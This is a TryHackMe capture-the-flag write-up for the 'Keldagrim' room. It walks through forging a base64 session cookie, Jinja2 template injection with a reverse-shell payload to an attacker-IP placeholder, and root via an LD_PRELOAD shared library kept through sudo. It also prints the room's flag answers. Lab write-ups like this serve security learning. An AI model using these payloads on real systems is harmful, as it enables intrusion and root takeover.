---
tags:
  - CTF
  - TryHackMe
  - writeup
  - cookie-manipulation
  - flask
  - include
  - jinja2
  - ld_preload
  - linux
  - privesc
  - ssti
  - sudo
  - werkzeug
  - ssti-(jinja2)
  - ld_preload-sudo-privesc
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
---

# Keldagrim — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **Category:** Cookie Manipulation / SSTI (Jinja2) / LD_PRELOAD Sudo Privesc
- **Link:** https://tryhackme.com/r/room/keldagrim
- **Creator:** optional

---

## Summary

RuneScape-themed Flask/Werkzeug web app (gold-selling site) with a base64-encoded session cookie that controls access levels. Changing the cookie from `guest` to `admin` (base64-encoded) unlocks the `/admin` page. The admin panel reflects a `sales` cookie value on the page, which is vulnerable to Server-Side Template Injection (SSTI) via Jinja2. SSTI provides RCE as user `jed`. Privilege escalation abuses `sudo /bin/ps` with `env_keep+=LD_PRELOAD` in the sudoers configuration, allowing a malicious shared library to be preloaded that spawns a root shell.

---

## Flags

| Question | Answer |
|----------|--------|
| user.txt | `thm{d55ac4d0a728741d7b8c23b999e73cf3}` |
| root.txt | `thm{bf2a087f833b58df233c0f24eac3aec5}` |

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV <TARGET_IP>
```

```
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu
80/tcp open  http    Werkzeug httpd 1.0.1 (Python 3.6.9)
```

Werkzeug confirms a Flask/Python web application.

### Web App -- Port 80

A gold-selling website for video games. The site has:
- A "Buy Gold" page with purchase options
- An `/admin` page (returns different content based on authorization)
- A session cookie set in the browser

### Cookie Analysis

The `session` cookie contains a base64-encoded value:

```bash
echo "Z3Vlc3Q=" | base64 -d
# guest
```

> [!warning] Unsigned Base64 Cookies
> A session cookie that's just raw base64 (not signed with itsdangerous or JWT) means the server trusts the client blindly. Decode it, change the value, re-encode, and swap.

---

## Exploitation -- Cookie Manipulation → SSTI

### Accessing /admin

Encode `admin` in base64 and replace the session cookie:

```bash
echo -n "admin" | base64
# YWRtaW4=
```

Set the cookie value to `YWRtaW4=` in the browser (DevTools → Application → Cookies) and navigate to `/admin`.

The admin page now shows a sales dashboard with a monetary value (e.g., "$2,165").

### Identifying SSTI

The admin page also sets a `sales` cookie containing a base64-encoded string that matches the text displayed on the page. Modifying this cookie changes the displayed value, confirming the cookie content is rendered server-side.

Test for SSTI by encoding a Jinja2 payload:

```bash
echo -n "{{7*7}}" | base64
# e3s3Kjd9fQ==
```

Set the `sales` cookie to `e3s3Kjd9fQ==` and refresh. If the page displays `49` instead of `{{7*7}}`, SSTI is confirmed.

### RCE via Jinja2 SSTI

Craft a reverse shell payload using Jinja2's access to Python internals:

```python
{{ request.application.__globals__.__builtins__.__import__("os").popen("bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1'").read() }}
```

Base64-encode the entire payload:

```bash
echo -n '{{ request.application.__globals__.__builtins__.__import__("os").popen("bash -c \"bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1\"").read() }}' | base64
```

Set the `sales` cookie to the encoded payload. Start a listener and refresh the admin page:

```bash
nc -lnvp 4444
```

```
jed@keldagrim:~$ id
uid=1000(jed) gid=1000(jed) groups=1000(jed),4(adm)
```

> [!tip] SSTI Payload Variations
> If the reverse shell payload has issues with special characters in base64, try a simpler two-step approach: first use SSTI to download a shell script (`wget`), then execute it. Or use a Python reverse shell via `os.popen()`.

### User Flag

```bash
cat /home/jed/user.txt
# thm{d55ac4d0a728741d7b8c23b999e73cf3}
```

---

## Privilege Escalation -- LD_PRELOAD + sudo /bin/ps

### Sudo Check

```bash
sudo -l
```

```
Matching Defaults entries for jed on keldagrim:
    env_reset, mail_badpass, secure_path=..., env_keep+=LD_PRELOAD

User jed may run the following commands on keldagrim:
    (ALL : ALL) NOPASSWD: /bin/ps
```

Two critical details:
1. `env_keep+=LD_PRELOAD` -- the `LD_PRELOAD` environment variable is preserved through sudo
2. `/bin/ps` can be run as root without a password

### LD_PRELOAD Attack

`LD_PRELOAD` specifies shared libraries to load before all others when a program executes. If preserved through sudo, a malicious library can execute code as root before the target binary even starts.

**Step 1: Create the malicious shared library**

```bash
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setresuid(0, 0, 0);
    system("/bin/sh");
}
EOF
```

**Step 2: Compile as a shared library**

```bash
gcc -fPIC -shared -o /tmp/evil.so /tmp/evil.c -nostartfiles
```

**Step 3: Execute sudo with LD_PRELOAD**

```bash
sudo LD_PRELOAD=/tmp/evil.so /bin/ps
```

```
# id
uid=0(root) gid=0(root) groups=0(root)
```

> [!note] Why This Works
> Normally, sudo strips dangerous environment variables like `LD_PRELOAD` via `env_reset`. But when `env_keep+=LD_PRELOAD` is explicitly set in sudoers, the variable survives. The `_init()` function in our library executes before `ps` starts, spawning a root shell. The `unsetenv("LD_PRELOAD")` prevents child processes from also loading the library (which could cause issues).

### Root Flag

```bash
cat /root/root.txt
# thm{bf2a087f833b58df233c0f24eac3aec5}
```

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| Gobuster on port 80 | No hidden directories beyond /admin |
| Default credentials on admin page | No login form; access is cookie-based |
| XSS via sales cookie | Value is rendered server-side, not client-side; SSTI is the vector |
| GTFOBins for /bin/ps | ps doesn't have a GTFOBins entry; the attack is LD_PRELOAD, not the binary itself |
| SUID binaries | Nothing exploitable in the SUID list |

---

## Bad Habits This Room Catches

> [!danger] **Decode and Inspect Every Cookie — Not Just Session Tokens**
> The entire foothold depends on decoding a base64 session cookie (`Z3Vlc3Q=` → `guest`), changing it to `admin`, and re-encoding. Most beginners see cookies in DevTools and ignore them unless they look like JWTs. The habit: decode every cookie value. If it's base64, hex, or URL-encoded, decode it. If the decoded value is a role or username, change it and test. Unsigned cookies are more common than you'd think.

> [!danger] **Read the Full `sudo -l` Output — Including the Defaults Line**
> The privesc isn't `sudo /bin/ps` (which has no GTFOBins entry) — it's the `env_keep+=LD_PRELOAD` in the Defaults line above it. Most beginners look at the allowed commands and miss the environment variable configuration. `LD_PRELOAD` preserved through sudo means *any* allowed command becomes root, regardless of what the binary does. Read every line of `sudo -l`, especially the Defaults.

> [!danger] **Test for SSTI When Input Is Reflected in Rendered Pages**
> The `sales` cookie value appears on the admin page. The instinct might be to test for XSS, but the value is rendered *server-side* (Jinja2 template). The test is simple: encode `{{7*7}}` in base64, set it as the cookie, refresh. If you see `49`, you have SSTI. Whenever user input appears in a rendered page from a Flask/Jinja2 app, test SSTI before XSS.

---

## Don't Walk Into This

> [!warning] **Looking for a Login Form on the Admin Page**
> There's no login form for `/admin`. The instinct is "admin page = credentials needed = brute force." But access control is entirely cookie-based. If you're looking for a login form or trying default credentials, you'll never find one. Check how the application determines your identity — on this box, it's a raw base64 cookie, not a login endpoint.

> [!warning] **Searching GTFOBins for `/bin/ps`**
> `ps` doesn't have a useful GTFOBins entry for privilege escalation. The instinct when you see `sudo /bin/ps` is to check GTFOBins for a shell escape. The actual vector is `LD_PRELOAD`, which works regardless of which binary sudo allows. Don't fixate on the allowed binary — look at the sudo *configuration* (env_keep, secure_path, etc.) for the real attack.

---

## Key Lessons

> [!tip] Base64 Cookies for Access Control
> When a session cookie is a simple base64 string (not signed/encrypted), try decoding it. If it says "guest," encode "admin" and swap it. Proper frameworks like Flask use signed cookies (itsdangerous), but misconfigured apps sometimes use raw base64. Always check.

> [!tip] SSTI via Cookie Injection
> When cookie values are reflected in rendered pages, test for SSTI with `{{7*7}}`. If it evaluates to `49`, you have template injection. Jinja2 is the most common target in Flask apps. The `request.application.__globals__` chain provides access to Python's `os` module for RCE.

> [!tip] LD_PRELOAD is a Privesc Goldmine
> When `sudo -l` shows `env_keep+=LD_PRELOAD`, any sudo command becomes a root shell vector, regardless of what the allowed binary is. Even harmless commands like `ps`, `ls`, or `id` become exploitable. The shared library's `_init()` function executes before the target program starts.

> [!tip] The LD_PRELOAD Shared Library Pattern
> The C code is always the same pattern: `_init()` function, `unsetenv("LD_PRELOAD")`, `setresuid(0,0,0)`, `system("/bin/sh")`. Compile with `gcc -fPIC -shared -o evil.so evil.c -nostartfiles`. Memorize this; it shows up in multiple CTFs.

> [!tip] Werkzeug = Flask = Jinja2 SSTI Candidate
> Seeing Werkzeug in nmap output means Flask, which uses Jinja2 templates. Any user input that gets rendered without proper escaping is a potential SSTI vector. Test with `{{7*7}}` first, then escalate to RCE payloads.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

## Tools Used

- `nmap`
- Browser DevTools (cookie manipulation)
- CyberChef / `base64` (encoding/decoding)
- `nc` (reverse shell listener)
- `gcc` (shared library compilation)
- LinPEAS (sudo enumeration)

---

## Tags

#ctf #thm #tryhackme #flask #werkzeug #ssti #jinja2 #cookie-manipulation #ld_preload #sudo #privesc #linux

---

*TryHackMe — Keldagrim | Pwned*
